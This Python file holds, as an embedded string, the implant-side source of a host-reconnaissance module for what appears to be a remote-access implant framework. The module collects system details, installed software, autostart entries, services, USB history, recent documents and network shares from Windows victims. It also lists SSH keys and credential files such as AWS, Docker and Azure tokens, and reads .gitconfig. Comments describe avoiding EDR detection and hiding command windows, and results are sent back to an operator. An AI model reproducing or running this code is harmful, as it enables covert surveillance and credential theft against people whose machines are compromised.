# -*- coding: utf-8 -*-
"""能力包 collect 的植入体侧源码字符串（数据文件，由 plugins.py 引用）。"""

# ---------------------------------------------------------------- 情报收集 --
_PACK_COLLECT = r'''
"""主机情报自动收集。

设计取向
    不是「把所有能拿的东西都拿一遍」，那会产出几十 MB 噪声，操作员根本
    看不完，而且目标机上大规模遍历文件系统是最容易触发 EDR 的行为之一。
    这里的取舍是：分 scope 分级，basic 秒级返回，all 才做全量遍历，
    creds 单独一档因为涉及隐私目录、体积大、风险高。

    输出统一是单个 JSON，字段名对齐服务端 collect_report 的解析约定，
    保证「一条命令拿全，服务端直接落盘成 recon_*.json」。
"""

import json, os, platform, socket, subprocess, sys, time


def _run(argv, timeout=20):
    try:
        p = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                           timeout=timeout, creationflags=0x08000000)
        return p.stdout.decode("gbk", "replace").strip()
    except Exception as e:
        return "ERR:%s" % e


def _basic(ex):
    import getpass
    info = {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "domain": os.environ.get("USERDOMAIN", ""),
        "os": platform.system() + " " + platform.release(),
        "version": platform.version(),
        "arch": platform.machine(),
        "pid": os.getpid(),
        "cwd": ex.cwd,
        "python": sys.version.split()[0],
        "boot": None,
        "cpu": platform.processor(),
        "cores": os.cpu_count(),
    }
    # 本机所有网卡地址，而不是只有默认出口那个
    ips = []
    try:
        for line in _run(["ipconfig"], 10).splitlines():
            s = line.strip()
            if "IPv4" in s or "IP Address" in s:
                v = s.split(":")[-1].strip()
                if v and v not in ips:
                    ips.append(v)
    except Exception:
        pass
    info["ips"] = ips
    try:
        info["uptime_s"] = int(time.time() - __import__("psutil").boot_time())
    except Exception:
        pass
    return info


def _software():
    """已安装软件清单。走注册表 Uninstall 三处，比 wmic 快且不弹窗。"""
    out = []
    try:
        import winreg
        keys = [
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
            (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
        ]
        for hive, path in keys:
            try:
                with winreg.OpenKey(hive, path) as root:
                    n = winreg.QueryInfoKey(root)[0]
                    for i in range(n):
                        try:
                            name = winreg.EnumKey(root, i)
                            with winreg.OpenKey(root, name) as sub:
                                def gv(k):
                                    try:
                                        return winreg.QueryValueEx(sub, k)[0]
                                    except Exception:
                                        return ""
                                disp = gv("DisplayName")
                                if not disp:
                                    continue
                                out.append({
                                    "name": str(disp),
                                    "version": str(gv("DisplayVersion")),
                                    "publisher": str(gv("Publisher")),
                                    "install_date": str(gv("InstallDate")),
                                })
                        except Exception:
                            continue
            except Exception:
                continue
    except Exception:
        pass
    # 去重：同一个软件常在 32/64 位两个视图里各出现一次
    seen = set()
    uniq = []
    for it in out:
        k = (it["name"], it["version"])
        if k in seen:
            continue
        seen.add(k)
        uniq.append(it)
    uniq.sort(key=lambda x: x["name"].lower())
    return uniq


def _autostart():
    """自启动项：注册表 Run 四键 + 启动目录。用于判断目标机的软件生态。"""
    items = []
    try:
        import winreg
        runs = [
            ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
            ("HKLM", winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
            ("HKCU", winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
            ("HKCU", winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
        ]
        for hive, root, path in runs:
            try:
                with winreg.OpenKey(root, path) as k:
                    n = winreg.QueryInfoKey(k)[1]
                    for i in range(n):
                        try:
                            name, val, _t = winreg.EnumValue(k, i)
                            items.append({"hive": hive, "name": str(name), "cmd": str(val)[:300]})
                        except Exception:
                            continue
            except Exception:
                continue
    except Exception:
        pass
    for d in ("%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
              "%PROGRAMDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"):
        p = os.path.expandvars(d)
        try:
            for fn in os.listdir(p):
                items.append({"hive": "startup", "name": fn, "cmd": p})
        except Exception:
            pass
    return items


def _services():
    """服务列表，只保留非微软的，微软自带的几百条对判断环境没帮助。"""
    out = []
    txt = _run(["sc", "query", "type=", "service", "state=", "all"], 25)
    cur = {}
    for line in txt.splitlines():
        s = line.strip()
        if s.startswith("SERVICE_NAME:"):
            if cur.get("name"):
                out.append(cur)
            cur = {"name": s.split(":", 1)[1].strip()}
        elif s.startswith("DISPLAY_NAME:"):
            cur["display"] = s.split(":", 1)[1].strip()
        elif s.startswith("STATE"):
            cur["state"] = s.split(":", 1)[1].strip().split()[0] if ":" in s else ""
    if cur.get("name"):
        out.append(cur)
    keep = []
    for it in out:
        d = (it.get("display") or "").lower()
        n = (it.get("name") or "").lower()
        if n.startswith(("microsoft", "windows", "wd", "wmi", "wlan", "wsc", "winmgmt")):
            continue
        if "microsoft" in d:
            continue
        keep.append(it)
    return keep


def _usb_history():
    """USB 存储设备历史。取证价值高：能判断这台机器插过哪些 U 盘。"""
    out = []
    try:
        import winreg
        path = r"SYSTEM\CurrentControlSet\Enum\USBSTOR"
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as k:
            n = winreg.QueryInfoKey(k)[0]
            for i in range(n):
                try:
                    dev = winreg.EnumKey(k, i)
                    with winreg.OpenKey(k, dev) as dk:
                        m = winreg.QueryInfoKey(dk)[0]
                        for j in range(m):
                            inst = winreg.EnumKey(dk, j)
                            entry = {"device": dev, "instance": inst}
                            try:
                                with winreg.OpenKey(dk, inst) as ik:
                                    for vn in ("FriendlyName", "Service", "ContainerID"):
                                        try:
                                            entry[vn.lower()] = str(winreg.QueryValueEx(ik, vn)[0])
                                        except Exception:
                                            pass
                            except Exception:
                                pass
                            out.append(entry)
                except Exception:
                    continue
    except Exception:
        pass
    return out


def _recent_docs(limit=60):
    """最近访问的文档。比全盘搜索精准得多，且几乎无 IO 开销。"""
    out = []
    p = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Recent")
    try:
        files = []
        for fn in os.listdir(p):
            if fn.lower().endswith(".lnk"):
                fp = os.path.join(p, fn)
                try:
                    files.append((os.path.getmtime(fp), fn[:-4]))
                except OSError:
                    continue
        files.sort(reverse=True)
        for mt, name in files[:limit]:
            out.append({"name": name, "mtime": int(mt)})
    except Exception:
        pass
    return out


def _network_shares():
    out = []
    txt = _run(["net", "use"], 10)
    for line in txt.splitlines():
        s = line.strip()
        if s and not s.startswith(("---", "会", "新", "下列", "命令", "There", "New", "Status", "The")):
            out.append(s)
    return out


def _creds_light(ex):
    """凭据相关的「轻量」采集：不碰浏览器数据库本体（体积大且被占用），
    只拿 SSH 私钥清单、git 配置、常见配置文件路径是否存在。"""
    out = {"ssh_keys": [], "git": [], "configs": []}
    home = os.path.expanduser("~")
    try:
        for fn in os.listdir(os.path.join(home, ".ssh")):
            out["ssh_keys"].append(fn)
    except Exception:
        pass
    try:
        cfg = os.path.join(home, ".gitconfig")
        if os.path.exists(cfg):
            with open(cfg, "r", encoding="utf-8", errors="replace") as fh:
                out["git"].append(fh.read()[:2000])
    except Exception:
        pass
    for rel in (".aws/credentials", ".docker/config.json", ".npmrc",
                ".pypirc", ".azure/accessTokens.json", "AppData/Roaming/FileZilla/recentservers.xml"):
        p = os.path.join(home, rel.replace("/", os.sep))
        if os.path.exists(p):
            out["configs"].append({"path": p, "size": os.path.getsize(p)})
    return out


def _collect(ex, args, emit):
    """args: scope=basic|all|creds"""
    scope = (args.get("scope") or "basic").lower()
    report = {
        "collected_at": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "scope": scope,
    }
    report["basic"] = _basic(ex)

    if scope in ("all", "creds"):
        report["software"] = _software()
        report["autostart"] = _autostart()
        report["services"] = _services()
        report["usb_history"] = _usb_history()
        report["recent_docs"] = _recent_docs()
        report["network_shares"] = _network_shares()

    if scope == "creds":
        report["creds"] = _creds_light(ex)

    emit((json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode(), eof=True)


COMMANDS = {"collect": _collect}
'''
